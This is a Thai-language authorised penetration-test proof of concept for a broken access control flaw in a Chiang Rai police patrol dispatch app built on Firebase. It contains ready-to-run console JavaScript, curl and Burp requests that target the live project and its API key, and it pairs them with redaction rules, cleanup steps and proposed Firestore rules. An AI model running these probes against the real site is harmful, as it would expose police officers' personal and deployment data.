# Proof-of-Concept (PoC) แบบละเอียด
## ระบบสั่งการสายตรวจ 191 ภ.จว.เชียงราย — การทดสอบที่ได้รับอนุญาต

> **อ่านก่อนใช้:** PoC เหล่านี้เขียนขึ้นจากการวิเคราะห์โค้ดฝั่ง client (static analysis) ภายใต้การอนุญาตเป็นลายลักษณ์อักษรจากอาจารย์ ผู้ทดสอบต้องรันด้วย**บัญชีที่ได้รับอนุญาตเท่านั้น** ทุกขั้นเป็น read-only หรือมี cleanup กำกับ และห้ามทำลายข้อมูลจริง ผลที่ได้ให้บันทึกลงตารางหัวข้อ 7 ของรายงานหลัก

> **เกณฑ์ตัดสินร่วม:** ได้ข้อมูล/เขียนสำเร็จ = **พบช่องโหว่** · ขึ้น `permission-denied` หรือ HTTP `403 PERMISSION_DENIED` = **ปลอดภัย (กฎทำงาน)**


---


## F-01 — Broken Access Control / IDOR — การอ่านข้ามสถานี (cross-station read) บน Cloud Firestore (users / roster / forcePlan / forceMonths / audit)

| | |
|---|---|
| **ความรุนแรง** | 🔴 Critical — เปิดเผย PII เจ้าหน้าที่ตำรวจจริงและข้อมูลกำลังพล/ผลัด/รอยตรวจสอบข้ามสถานีทั้งจังหวัดต่อบัญชีสิทธิ์ต่ำสุด. หากพบว่าอ่านได้แม้ไม่ล็อกอิน (Probe E2) ให้ถือว่ารุนแรงสูงสุด (public data exposure). |
| **ประเภท** | Broken Access Control / IDOR (cross-tenant read) — OWASP A01:2021; CWE-639 Authorization Bypass Through User-Controlled Key; CWE-284 Improper Access Control. บริบท Firebase: client-side-only authorization (ขาด/อ่อนแรง server-side Firestore Security Rules). |
| **ความมั่นใจ** | medium — ความมั่นใจว่า "วิธีทดสอบถูกต้องและจะชี้ขาดได้" = สูง; แต่ความมั่นใจว่า "ช่องโหว่มีอยู่จริงบน live" = ปานกลาง เพราะยังไม่เคยเห็นกฎที่ deploy จริง. หลักฐานฝั่ง client ที่หนุนว่าน่าจะมีจริง: (1) ไม่มี backend + กรองฝั่ง client อย่างเดียว; (2) ไฟล์ report/firestore.rules เป็นกฎ "ที่เสนอเพื่อปิด F-01..F-05" (header บรรทัด 4-6) จึงสื่อว่ากฎ live ปัจจุบันยังไม่มีการแยกสถานี. จุดที่ยังไม่ยืนยัน: ถ้ากฎ live เผอิญบังคับ isolation อยู่แล้ว F-01 จะเป็น false positive — ยืนยันได้ด้วยการรัน Probe A–E จริงเท่านั้น. |

**วัตถุประสงค์:** พิสูจน์ว่าบัญชีสิทธิ์ต่ำสุด PATROL_MOBILE (หรือ DUTY_20) ของสถานี A สามารถอ่านเอกสารที่ค่าสถานี != A ได้สำเร็จ ซึ่งละเมิด NFR-21 (PATROL/DUTY20/STATION ต้องเห็นเฉพาะ สภ. ตนเอง). ต้นเหตุเชิงสถาปัตยกรรม: ระบบไม่มี backend — เบราว์เซอร์คุย Cloud Firestore ตรง ๆ และการ "กรองเฉพาะสถานีตัวเอง" ทำฝั่ง client เท่านั้น (where('station','==',myStation)) ดังนั้นการแยกข้อมูลระดับสถานีจึงขึ้นกับ firestore.rules ที่ deploy อยู่จริงเพียงอย่างเดียว. ผู้ทดสอบข้ามตัวกรองฝั่ง client แล้วยิง query/REST ตรงไปยัง Firestore เพื่อดูว่าดึงข้อมูลสถานีอื่นออกมาได้หรือไม่. เป็นการทดสอบ READ-ONLY ล้วน ไม่ create/update/delete ใด ๆ บน live.

**เงื่อนไขก่อนทดสอบ (Preconditions):**
- ได้รับอนุญาตเป็นลายลักษณ์อักษรจากผู้สอน (authorized engagement) อยู่กับตัว
- บัญชีทดสอบสิทธิ์ต่ำสุดที่ผู้สอนจัดให้: role = PATROL_MOBILE (หรือ DUTY_20), active:true, station = A — จดรหัสสถานี A ที่แน่นอน
- ยืนยัน 'ชื่อฟิลด์จริง' ที่ใช้แทนสถานีจาก Step 0 ก่อนทดสอบ: users มีทั้ง station, unitId, unitCode — isolation อาจผูกกับ field ใดก็ได้; ใส่ field ผิดจะได้ size:0 (false negative)
- ทราบหรือจะค้นพบใน Probe A: (ก) ค่าสถานีอื่น B (B != A), (ข) document id ของสถานี B — เช่น uid ของเจ้าหน้าที่สถานี B สำหรับ direct get, และรหัสสถานีที่ใช้เป็น doc id ของ forcePlan/teamRoster
- เอกสาร users/{ownUid} ของบัญชีทดสอบมีอยู่จริง และ get สำเร็จใน Step 0 — เป็น POSITIVE CONTROL: ถ้าการอ่าน 'ของตัวเอง' ก็ถูกปฏิเสธด้วย แปลว่าบัญชี/คอนฟิกพัง ไม่ใช่ 'ปลอดภัย' (ดู FP #11)
- Chrome + DevTools; เปิด https://police-rtm62-cr.web.app/ และล็อกอินสำเร็จ เพื่อให้ Firebase compat SDK v10.12.2 โหลด (เรียก firebase.firestore() / firebase.auth() ใน console ได้)
- สำหรับ curl/Burp: คัดลอก Firebase ID token ของบัญชีทดสอบจาก console (bearer credential อายุ ~1 ชม. — ต้อง redact ในหลักฐาน); web apiKey เป็นค่าสาธารณะ ไม่ใช่ความลับและไม่ใช่ตัวช่องโหว่
- ทดสอบใน session ที่เพิ่งล็อกอินและใช้ get({source:'server'}) ทุกครั้ง เพื่อตัดผลจาก local cache/IndexedDB
- เครือข่ายออนไลน์ขณะทดสอบ: source:'server' จะโยน 'unavailable' ถ้าออฟไลน์ — อย่าสับสนกับ 'permission-denied'
- (เฉพาะขั้น re-verify) ติดตั้ง Firebase CLI + Emulator + @firebase/rules-unit-testing และเตรียม seed ข้อมูล 2 สถานี

**เครื่องมือ:**
- Chrome DevTools Console (หลัก — ใช้ firebase.firestore()/firebase.auth() ที่ compat SDK ของแอปโหลดไว้แล้ว; รองรับ top-level await และ copy())
- curl (ยืนยันแบบไม่พึ่ง SDK ผ่าน Firestore REST API — ทั้งแบบมี token ของผู้ทดสอบ และแบบไม่ส่ง Authorization header)
- Burp Suite (ทางเลือก — ดักและ replay คำขอ REST ไปยัง firestore.googleapis.com ใน Repeater เพื่อไล่ทีละคอลเลกชัน)
- Firebase Emulator + @firebase/rules-unit-testing (ใช้ในขั้น re-verify เท่านั้น ไม่ยิงใส่ live)

**ขั้นตอน:**

**1. STEP 0 (baseline + POSITIVE CONTROL): ล็อกอินหน้าแอป live ด้วยบัญชีสิทธิ์ต่ำสุด เปิด DevTools (F12) > Console ยืนยันว่าเราเป็นใคร/สถานีตัวเอง และ 'ชื่อฟิลด์สถานีจริง'. การอ่านเอกสารตัวเองต้องสำเร็จ = positive control ที่พิสูจน์ว่าบัญชี/กฎทำงานปกติ (ไว้แยกจากกรณีทุกอย่างพังทั้งระบบ). READ-ONLY.**

```js
const db = firebase.firestore();
const me = firebase.auth().currentUser;
console.log('UID=', me && me.uid, '| EMAIL=', me && me.email);
const mine = await db.collection('users').doc(me.uid).get({source:'server'}); // POSITIVE CONTROL: ต้อง exists=true
console.log('own-doc exists=', mine.exists);
const d = mine.data() || {};
const myStation = d.station, myRole = d.role, myActive = d.active;
console.log('MY STATION=', myStation, '| ROLE=', myRole, '| ACTIVE=', myActive);
console.log('station-like fields ->', {station:d.station, unitId:d.unitId, unitCode:d.unitCode}); // ยืนยันชื่อฟิลด์จริง
```

_ผลที่ควรเห็น:_ exists=true และล็อกข้อมูลบัญชีตัวเอง: role=PATROL_MOBILE (หรือ DUTY_20), active:true. จดว่า 'ฟิลด์ใด' เป็นตัวแทนสถานีจริง (station/unitCode/unitId) เพื่อใช้ใน Probe ถัด ๆ ไป. ถ้า exists=false หรือ get โยน error -> หยุด เป็นปัญหาบัญชี/คอนฟิก (FP #11) ยังสรุป 'ปลอดภัย' ไม่ได้. ถ้า role สูง (ADMIN/CENTER_191/DEPUTY_CMDR) -> หยุด เป็นบัญชีผิด (FP #6-7).

**2. STEP 1 — Probe A (discovery + ตรวจกว้างสุด): สั่ง list ทั้งคอลเลกชัน users โดยไม่ใส่ filter. ใช้ทั้งเพื่อ 'ค้นพบ' ค่า B และ victimUid สำหรับ probe ถัดไป และเพื่อดูว่าเห็นหลายสถานีหรือไม่. READ-ONLY.**

```js
try {
  const snap = await db.collection('users').get({source:'server'});
  const stations = [...new Set(snap.docs.map(x => x.data().station))];
  const others = snap.docs.filter(x => x.data().station !== myStation);
  console.log('users total =', snap.size, '| distinct stations =', stations, '| OTHER-station docs =', others.length);
  others.slice(0,3).forEach(x => console.log('CANDIDATE victimUid=', x.id, '| station=', x.data().station));
} catch (e) { console.log('DENIED/other:', e.code, '|', e.message); }
```

_ผลที่ควรเห็น:_ มีช่องโหว่ -> size>0 และ distinct stations มีค่า != myStation (others.length>0); เก็บ uid+station ของสถานีอื่นไว้ใช้ Probe B/C. ปลอดภัย (หรือกฎถูกต้อง) -> โยน 'permission-denied'. หมายเหตุสำคัญ: 'bare list ถูกปฏิเสธ' ไม่ได้แปลว่า isolation ทำงาน — Firestore ปฏิเสธ list ที่พิสูจน์ไม่ได้ว่าทุกผลผ่านกฎ per-doc อยู่แล้ว ต้องรัน Probe B และ C เสมอ (FP #3).

**3. STEP 2 — Probe B (query ข้ามสถานีเจาะจง): เลือกค่า B จากผู้สอนหรือจาก Probe A แล้ว query users ของสถานี B. แยก 3 ผลให้ชัด: leak / inconclusive-empty / denied. READ-ONLY.**

```js
const B = '<OTHER_STATION_CODE>';   // ค่า != myStation; ใช้ 'ฟิลด์จริง' จาก Step 0 (ถ้าไม่ใช่ station ให้เปลี่ยน key ด้านล่าง)
try {
  const q = await db.collection('users').where('station','==', B).get({source:'server'});
  if (q.empty) {
    console.log('INCONCLUSIVE: อ่านสำเร็จแต่ 0 เอกสาร — ตรวจว่า B ถูก และชื่อฟิลด์สถานีถูก (เทียบ Probe A); ยังสรุปไม่ได้');
  } else {
    console.log('LEAK? cross-station users in', B, '=', q.size);
    q.forEach(x => console.log(x.id,'| station=',x.data().station,'| role=',x.data().role,'| name=',x.data().name));
  }
} catch (e) { console.log('DENIED (น่าจะปลอดภัย):', e.code, '|', e.message); }
```

_ผลที่ควรเห็น:_ มีช่องโหว่ -> q.size>0 และทุกแถว station==B (!=myStation) พร้อม name/role/PII. ปลอดภัย -> throw 'permission-denied'. กับดัก: 'อ่านสำเร็จ 0 เอกสาร' (q.empty, ไม่ throw) != ปลอดภัย — อาจใส่ B ผิดหรือชื่อฟิลด์ผิด ให้กลับไปยืนยันกับ Probe A (FP #5).

**4. STEP 3 — Probe C (direct get = IDOR แท้, หลักฐานสะอาดที่สุด): อ่านเอกสารเดี่ยวด้วย uid ของสถานีอื่นโดยตรง (จาก Probe A หรือผู้สอน). สำคัญเพราะกฎ get กับ list ประเมินต่างกัน — list อาจถูกบล็อกแต่ direct get ยังรั่ว; และผล 'denied' ของ Probe B อาจเป็น artifact ของรูป query ไม่ใช่ isolation จริง จึงต้องยืนยันด้วย get (FP #4). READ-ONLY.**

```js
const victimUid = '<OTHER_STATION_UID>';   // uid ที่รู้ว่ามีจริงและ station != A
try {
  const r = await db.collection('users').doc(victimUid).get({source:'server'});
  console.log('exists=', r.exists, '| station=', r.data() && r.data().station, '| role=', r.data() && r.data().role, '| name=', r.data() && r.data().name);
} catch (e) { console.log('DENIED (น่าจะปลอดภัย):', e.code, '|', e.message); }
```

_ผลที่ควรเห็น:_ มีช่องโหว่ -> คืนเอกสารที่ station != myStation (exists=true). ปลอดภัย -> throw 'permission-denied' (ตามกฎที่เสนอ บรรทัด 52-56 PATROL_MOBILE อ่านได้เฉพาะ users/{ownUid} ของตัวเอง จึงถูกปฏิเสธสำหรับ uid อื่นทุกตัว). ถ้า exists=false โดยไม่ throw = uid ไม่มีจริง ไม่ใช่ 'ปลอดภัย' — เลือก uid อื่นจาก Probe A.

**5. STEP 4 — Probe D (ไล่คอลเลกชันอ่อนไหวอื่น + POSITIVE CONTROL ของ forcePlan): ทำซ้ำรูปแบบอ่านข้ามสถานีกับ roster / forcePlan / audit. forcePlan/teamRoster ใช้รหัสสถานีเป็น document id โดยตรง จึงใช้ direct get เป็น IDOR ที่สะอาด และเพิ่ม get ของ 'สถานีตัวเอง' เป็น positive control เพื่อแยก 'isolation ปลอดภัย' ออกจาก 'ทุกอย่างถูกปฏิเสธเพราะคอนฟิกพัง'. audit อาจไม่มีฟิลด์ station -> ถ้า query ไม่ได้ผลให้ทำเครื่องหมาย inconclusive ไม่ใช่ 'ปลอดภัย'. READ-ONLY.**

```js
// roster: list (ดูสถานีที่ปนมา) — denied/empty ตีความตาม Probe A/B
try { const r = await db.collection('roster').get({source:'server'});
  console.log('roster size=', r.size, '| stations=', [...new Set(r.docs.map(x=>x.data().station))]); }
catch(e){ console.log('roster DENIED:', e.code); }

// forcePlan POSITIVE CONTROL: อ่านสถานีตัวเองต้องสำเร็จ (กฎบรรทัด 94 canReadStation(myStation)=true สำหรับ active PATROL)
try { const own = await db.collection('forcePlan').doc(myStation).get({source:'server'});
  console.log('forcePlan[own='+myStation+'] exists=', own.exists, '(ควรสำเร็จ = control)'); }
catch(e){ console.log('forcePlan OWN DENIED (คอนฟิก/กฎผิด, อย่าสรุปว่าปลอดภัย):', e.code); }

// forcePlan IDOR: direct get สถานีอื่น
try { const fp = await db.collection('forcePlan').doc(B).get({source:'server'});
  console.log('forcePlan['+B+'] exists=', fp.exists, '| data=', fp.data()); }
catch(e){ console.log('forcePlan['+B+'] DENIED (น่าจะปลอดภัย):', e.code); }

// audit ข้ามสถานี (ฟิลด์ station ยังไม่ยืนยัน — ถ้า empty ให้ถือ inconclusive)
try { const a = await db.collection('audit').where('station','==', B).get({source:'server'});
  console.log('audit in', B, '=', a.size, a.empty ? '(INCONCLUSIVE: audit อาจไม่มีฟิลด์ station)' : '');
  a.forEach(x=>console.log(x.id, x.data())); }
catch(e){ console.log('audit DENIED:', e.code); }
```

_ผลที่ควรเห็น:_ มีช่องโหว่ -> คำสั่งใดคำสั่งหนึ่งคืนข้อมูลของสถานี B (forcePlan[B]/roster ปน B/audit B). ปลอดภัย -> forcePlan[own] สำเร็จ แต่ forcePlan[B]/cross-station ทั้งหมด throw 'permission-denied'. ระวัง: forcePlan[own] ถูกปฏิเสธ = กฎ/คอนฟิกผิด ไม่ใช่ 'ปลอดภัย'; audit empty = inconclusive (ตรวจฟิลด์จริงของ audit ก่อน).

**6. STEP 5 — Probe E1 (ยืนยันผ่าน REST ด้วย token ของผู้ทดสอบเอง): พิสูจน์ว่าเป็นช่องโหว่ 'ที่กฎ' ไม่ใช่บั๊ก client-side filter. คัดลอก ID token ตัวเอง (REDACT) แล้วยิง curl. READ-ONLY (pageSize เล็ก = minimally invasive).**

```bash
// ใน console: copy token (อย่าวางลงรายงานดิบ)
copy(await firebase.auth().currentUser.getIdToken());

// ใน shell (bash): list users ข้ามสถานีผ่าน REST
curl -s -D - \
  'https://firestore.googleapis.com/v1/projects/police-rtm62-cr/databases/(default)/documents/users?pageSize=10&key=AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc' \
  -H 'Authorization: Bearer <ID_TOKEN>' | head -c 4000
# PowerShell: ใช้ curl.exe และคง single quote รอบ URL เพื่อกัน '(default)' ถูกตีความ
```

_ผลที่ควรเห็น:_ มีช่องโหว่ -> HTTP/2 200 และ body JSON มีเอกสาร users ที่ฟิลด์สถานี != myStation. ปลอดภัย -> HTTP/2 403 status PERMISSION_DENIED. ข้อควรระวัง: HTTP 401 UNAUTHENTICATED = token หมดอายุ ไม่ใช่ 'ปลอดภัย' — รีเฟรชด้วย await firebase.auth().currentUser.getIdToken(true) แล้วลองใหม่ (FP #8).

**7. STEP 5b — Probe E2 (วัดความรุนแรง: อ่านแบบ 'ไม่ล็อกอิน'): ยิง REST เดิมแต่ 'ไม่ส่ง' Authorization header เลย เพื่อตรวจว่าข้อมูลเปิดสาธารณะหรือไม่. ถ้าได้ 200 = รุนแรงสูงสุด (public exposure). READ-ONLY, pageSize เล็ก.**

```bash
curl -s -D - \
  'https://firestore.googleapis.com/v1/projects/police-rtm62-cr/databases/(default)/documents/users?pageSize=5&key=AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc' \
  | head -c 2000
```

_ผลที่ควรเห็น:_ อ่านได้แม้ไม่ล็อกอิน -> HTTP/2 200 + body มีเอกสาร users = public data exposure (ยกระดับความรุนแรง, รายงานเพิ่มใน F-01). ต้องล็อกอินก่อน -> HTTP/2 401 UNAUTHENTICATED หรือ 403 PERMISSION_DENIED (กรณีนี้ F-01 ยังคงเป็นเรื่อง cross-station โดยบัญชีที่ล็อกอิน ตาม Probe E1). อย่าสับสน 401 ที่นี่กับ 'ปลอดภัยต่อ cross-station' — เป็นคนละ assertion.

**8. STEP 6 (ทางเลือก) — Burp replay ไล่คอลเลกชัน: ตั้ง Burp เป็น proxy ของ Chrome ดักคำขอ GET ไป firestore.googleapis.com ส่งเข้า Repeater แล้วเปลี่ยน path คอลเลกชัน (users -> roster -> teamRoster -> forcePlan -> audit) โดยคง header เดิม (Authorization ของผู้ทดสอบ). READ-ONLY.**

```bash
# Repeater (แก้ path ต่อคอลเลกชัน, header เดิม):
GET /v1/projects/police-rtm62-cr/databases/(default)/documents/roster?pageSize=10&key=AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc HTTP/2
Host: firestore.googleapis.com
Authorization: Bearer <ID_TOKEN>
```

_ผลที่ควรเห็น:_ เหมือน Step 5 ต่อคอลเลกชัน: 200 + เอกสารข้ามสถานี = พบช่องโหว่; 403 PERMISSION_DENIED = กฎปฏิเสธ.

**9. STEP 7 — Re-verify หลังแก้ไข (ไม่แตะ live): นำ report/firestore.rules ไป deploy บน Firebase Emulator (หรือ staging ที่ไม่ใช่ production) ที่ seed 2 สถานี (A, B) และบัญชี PATROL_MOBILE/สถานี A ที่ active:true แล้วรัน Probe A–E ชุดเดิมชี้ไปที่ endpoint ของ emulator. ห้ามรัน 'การเขียน' ใด ๆ ใส่ live.**

```bash
firebase emulators:start --only firestore
# จากนั้นรัน console/REST probes ชุดเดิม ชี้ไปที่ emulator host:port ด้วยผู้ใช้ทดสอบ PATROL_MOBILE/สถานี A
# (รัน unit test ด้วย @firebase/rules-unit-testing: assert PATROL สถานี A อ่านสถานี B = denied, อ่าน users/{ownUid}=allowed, forcePlan[A]=allowed)
```

_ผลที่ควรเห็น:_ หลังแก้: ทุกการอ่านข้ามสถานีคืน 'permission-denied' / HTTP 403. การอ่านที่ยังสำเร็จมีเพียง: users/{ownUid} ของตัวเอง, forcePlan[A]/teamRoster[A]/roster(station==A) ของสถานีตัวเอง (positive controls). ถ้า positive controls พังด้วย = กฎยังผิด ต้องแก้ก่อน production.


**❌ ผลเมื่อมีช่องโหว่:** พบช่องโหว่จริงเมื่อบัญชี PATROL_MOBILE/DUTY_20 ของสถานี A อ่านเอกสารที่ค่าสถานี != A ได้สำเร็จ โดยการอ่าน 'ของตัวเอง' ใน Step 0 สำเร็จเป็น positive control: Probe A คืน distinct stations > 1 (OTHER-station docs > 0); Probe B/C คืนเอกสาร users ที่ station==B พร้อม name/role/PII ของเจ้าหน้าที่สถานีอื่น (Probe C direct get คือหลักฐาน IDOR ที่สะอาดที่สุด); Probe D คืน forcePlan[B]/roster/audit ของสถานี B ขณะที่ forcePlan[own] ก็สำเร็จ; Probe E1 ได้ HTTP 200 + body ที่มีฟิลด์สถานี != A. แม้เพียง 'หนึ่ง' เอกสารที่สถานี != A (ยืนยันว่าไม่ใช่ empty/ชื่อฟิลด์ผิด และ Step 0 อ่านตัวเองได้) ก็ยืนยันการละเมิด NFR-21. ถ้า Probe E2 (ไม่ล็อกอิน) ได้ 200 ด้วย = public exposure ยกระดับความรุนแรง.

**✅ ผลเมื่อปลอดภัย:** ระบบปลอดภัยเมื่อ 'การอ่านของตัวเองสำเร็จ แต่ทุกการอ่านข้ามสถานีถูกปฏิเสธ': ใน Step 0 users/{ownUid} get สำเร็จ (และ forcePlan[A] ใน Probe D สำเร็จ) = positive control ยืนยันบัญชี/กฎทำงาน; ขณะที่ Probe B/C/D/E ข้ามสถานีทั้งหมด -> SDK โยน FirebaseError code 'permission-denied' ('Missing or insufficient permissions.'), REST คืน HTTP 403 PERMISSION_DENIED. การอ่านที่ 'สำเร็จ' มีเพียงเอกสารของสถานีตนเอง (และสำหรับ PATROL_MOBILE คือ users/{ownUid} เท่านั้น ตามกฎที่เสนอ). สำคัญ: ผลลัพธ์ที่ไม่ใช่ 'ปลอดภัย' = (ก) size:0 โดยไม่ throw (อาจใส่ B/ชื่อฟิลด์ผิด = inconclusive), (ข) 401 UNAUTHENTICATED (token หมดอายุ = รีเฟรชแล้วลองใหม่), (ค) 'unavailable' (ออฟไลน์), (ง) positive control เองก็ถูกปฏิเสธ (คอนฟิก/บัญชีพัง). นี่คือพฤติกรรมที่ report/firestore.rules สร้าง: users read บรรทัด 52-56, roster read 79, forcePlan/teamRoster read 94/98, forceMonths 102, audit read 108-109, default-deny 128-129.

**หลักฐานที่ต้องเก็บ:**
- Screenshot console Step 0: own-doc exists=true + MY STATION/ROLE/ACTIVE + station-like fields — black-bar uid/email จริงถ้าเป็นบัญชีบุคคล (นี่คือ positive control)
- Screenshot Probe A: total / distinct stations / OTHER-station docs (หลักฐานหลักว่าเห็นหลายสถานี)
- Screenshot Probe B/C: 1-3 เอกสารข้ามสถานี โดย black-bar PII จริง (name, email, phone, เลขประจำตัว/ยศ, approvedBy) — คงไว้เฉพาะฟิลด์สถานีและจำนวน ซึ่งเป็นสาระของหลักฐาน; Probe C (direct get) เน้นเป็นหลักฐาน IDOR
- ข้อความ error เต็ม (code + message) ของกรณีที่ถูกปฏิเสธ เพื่อแยกสถานะ secure vs inconclusive
- Probe D: บรรทัด forcePlan[own] สำเร็จ (control) เทียบกับ forcePlan[B]/cross-station ที่รั่วหรือถูกปฏิเสธ
- Probe E1: บรรทัดสถานะ HTTP (200/403/401) + snippet JSON ที่โชว์ฟิลด์สถานี != A — black-bar PII และ document name/uid จริง
- Probe E2: บรรทัดสถานะ HTTP แบบไม่ล็อกอิน (200 = public exposure vs 401/403) — black-bar ข้อมูลใด ๆ ที่หลุด
- บันทึกค่าเทียบหัวใจหลักฐาน: myStation (A) เทียบ station ที่อ่านได้ (B); ชื่อฟิลด์สถานีจริงที่ยืนยัน; วันเวลาทดสอบ; อีเมลบัญชีทดสอบ (redacted)
- อย่าเก็บ ID token ดิบลงรายงาน — ปิดบัง/ลบ (bearer อายุ ~1 ชม.)
- เก็บเฉพาะจำนวนเอกสารเท่าที่พอพิสูจน์ (2-3 รายการ) — ห้าม export รายชื่อผู้ใช้/PII ทั้งคอลเลกชัน (minimally invasive)

**🧹 การคืนค่า (Cleanup):** PoC นี้เป็น READ-ONLY ทั้งหมด — ไม่ create/update/delete เอกสารใด ๆ ใน Firestore จึงไม่ต้องกู้คืนข้อมูลและ live ไม่ถูกแก้ไข. session hygiene หลังทดสอบ: (1) ออกจากบัญชีทดสอบ: await firebase.auth().signOut(); (2) ลบ/ปิดบัง ID token ที่ copy ไว้ (หมดอายุเองใน ~1 ชม. แต่อย่าเก็บลงไฟล์/รายงานแบบดิบ) — ถ้ากังวลเรื่องรั่ว เปลี่ยนรหัสผ่านบัญชีทดสอบเพื่อ revoke refresh token; (3) ลบ/redact ไฟล์ผลลัพธ์ที่มี PII ดิบ (console export, curl output) ก่อนจัดเก็บ; (4) ถ้าใช้เครื่องสาธารณะ ล้าง Firebase local cache/IndexedDB ของเบราว์เซอร์ (DevTools > Application > Clear storage); (5) Step 7 ทำบน Emulator/staging เท่านั้น แล้ว firebase emulators:stop / ปิด process — ไม่กระทบ production. ไม่มีการทดสอบเขียน/ยกระดับสิทธิ์ใน finding นี้ จึงไม่มีขั้น revert ข้อมูล.

**⚠️ กับดัก False-Positive/Negative:** 1) อ่านเอกสาร/สถานี 'ของตัวเอง' = พฤติกรรมปกติ (และเป็น positive control) อย่ารายงานเป็นช่องโหว่ — การพบต้องมีสถานี != A. 2) UI ที่โชว์เฉพาะสถานีตัวเองไม่ใช่ข้อพิสูจน์ความปลอดภัย: client กรองด้วย where('station','==',myStation) ฝั่งเบราว์เซอร์; ความปลอดภัยอยู่ที่ rules เท่านั้น ต้องทดสอบผ่าน SDK/REST ดิบ. 3) Probe A (bare list) ถูกปฏิเสธ != isolation ทำงาน — Firestore ปฏิเสธ list ที่พิสูจน์ไม่ได้ว่าทุกผลผ่านกฎ per-doc อยู่แล้ว ขณะที่ direct get (Probe C) หรือ query รูปอื่นอาจยังรั่ว; ต้องรัน B และ C เสมอ. 4) กลับกัน permission-denied บน filtered query (Probe B) อาจเป็น artifact ของรูป query ไม่ใช่ isolation จริง — ยืนยันด้วย direct get (Probe C) ด้วย doc id สถานีอื่นที่รู้ว่ามีจริงก่อนสรุป. 5) size:0 โดยไม่ throw != ปลอดภัย — อาจเป็นคอลเลกชันว่าง, ใส่รหัส B ผิด, หรือใส่ 'ชื่อฟิลด์สถานีผิด' (users มี station/unitId/unitCode — isolation อาจผูกคนละฟิลด์); ต้องแยก 'อ่านสำเร็จ 0 เอกสาร' (inconclusive) ออกจาก 'ถูกปฏิเสธ (throw)' และยืนยันว่า B มีข้อมูลจริงจาก Probe A. 6) บัญชีทดสอบต้องเป็น PATROL_MOBILE/DUTY_20 ของสถานี A และ active:true (ตรวจ Step 0) — ถ้าถูกยกระดับ (ADMIN/CENTER_191/DEPUTY_CMDR) การอ่านข้ามสถานีเป็นเรื่องปกติ = false positive. 7) DEPUTY_CMDR/CENTER_191/ADMIN อ่านทั้งจังหวัดได้ตามออกแบบ — ถ้าทดสอบด้วย role เหล่านี้ ประเด็นคือ 'อ่าน PII เต็มทั้งจังหวัดได้' (ควรเห็นแค่ callsign) ซึ่งเป็น assertion คนละข้อ (ดู mapsToFix) อย่าปนกับ F-01. 8) REST 401 UNAUTHENTICATED = token หมดอายุ ไม่ใช่ 'ปลอดภัย' — รีเฟรช getIdToken(true) แล้วลองใหม่; เฉพาะ 403 PERMISSION_DENIED เท่านั้นที่แปลว่า rules ปฏิเสธ. 9) apiKey สาธารณะไม่ใช่ช่องโหว่และไม่ใช่สาเหตุ — อย่ารายงานว่า key รั่ว; ช่องโหว่คือ rules. 10) SDK อาจอ่านจาก local cache — ใช้ get({source:'server'}) และทดสอบใน session ที่เพิ่งล็อกอิน; แต่ source:'server' จะโยน 'unavailable' ถ้าออฟไลน์ อย่าตีความว่า permission-denied. 11) ถ้า positive control เอง (users/{ownUid} get ใน Step 0 หรือ forcePlan[own] ใน Probe D) ถูกปฏิเสธ — แปลว่าบัญชี/กฎตั้งค่าผิด (เช่นเอกสาร users ของบัญชีทดสอบหาย/active=false ซึ่ง me()/isActive() พึ่งพา) 'อย่าสรุปว่าปลอดภัย' ต้องแก้คอนฟิกก่อนแล้วทดสอบใหม่. 12) audit อาจไม่มีฟิลด์ station (เขียนฝั่ง client สคีมาไม่ยืนยัน) — audit query ที่ได้ empty ให้ถือ inconclusive และไปยืนยันฟิลด์จริงก่อน. 13) forcePlan/teamRoster doc id เป็น 'รหัสสถานี' ซึ่งรูปแบบอาจต่างจากค่าในฟิลด์ users.station — ใช้รหัสที่ถูกต้องตรงตามที่ระบบใช้เป็น doc id.

**🛠️ เชื่อมกับการแก้ไข:** ปิดช่องโหว่โดย deploy ชุดกฎที่เสนอใน F:\\Code\\try-Hack\\report\\firestore.rules (ย้ายการตัดสินใจสิทธิ์มาฝั่งเซิร์ฟเวอร์). จุดที่ปิด F-01 โดยตรง: (a) helper me()/myStation()/myRole()/isActive()/isProvinceWide()/canReadStation() บรรทัด 22-42 อ่าน role/station จาก users/{request.auth.uid}; (b) users read บรรทัด 52-56 อนุญาตเฉพาะเจ้าของ uid / province-wide / (DUTY_20|STATION_CMD สถานีเดียวกัน) — PATROL_MOBILE อ่านได้แค่เอกสารตัวเอง; (c) roster read 79, forcePlan/teamRoster read 94/98, forceMonths 102, audit read 108-109 ผูกกับ canReadStation()/same-station; (d) default-deny 128-129. ข้อควรระวังเพิ่มเติมที่ reviewer เน้น: (1) Firestore rules ไม่ได้ทำหน้าที่ 'กรอง' ผลลัพธ์ — ต้องแก้ client ให้ทุก list query ใส่ where('station','==',myStation) ไม่งั้น query จะถูกปฏิเสธทั้งคำสั่งแม้แต่สถานีตัวเอง (ทำให้ positive control ของ PATROL เหลือเพียง own-doc get และ own-station forcePlan เท่านั้น ซึ่งถูกต้องตามดีไซน์); (2) NFR-21 กำหนด DEPUTY_CMDR เห็นทั้งจังหวัดแต่ 'callsign-only ไม่มี PII เต็ม' แต่กฎที่เสนอ (52-56) ยังให้ province-wide อ่าน users เต็มทั้ง doc — Firestore rules กรองระดับ field ไม่ได้ จึงต้องแยก PII ออกเป็นเอกสาร/subcollection ต่างหากที่ province-wide role อ่านไม่ได้ (หรือทำ projection ผ่าน callable/export ฝั่งเซิร์ฟเวอร์) เพื่อให้ตรง NFR-21 จริง; (3) ก่อน deploy ยืนยัน 'ชื่อฟิลด์จริง' ที่ใช้แยกสถานี (station vs unitCode vs unitId) ให้กฎอ้างฟิลด์ที่ถูก ไม่งั้นกฎจะบล็อกผิด/ปล่อยผิด. สุดท้าย เขียน unit test ด้วย @firebase/rules-unit-testing ยืนยัน: PATROL/DUTY20 สถานี A อ่านสถานี B = denied, อ่าน users/{ownUid}=allowed, forcePlan[A]=allowed ก่อนขึ้น production.

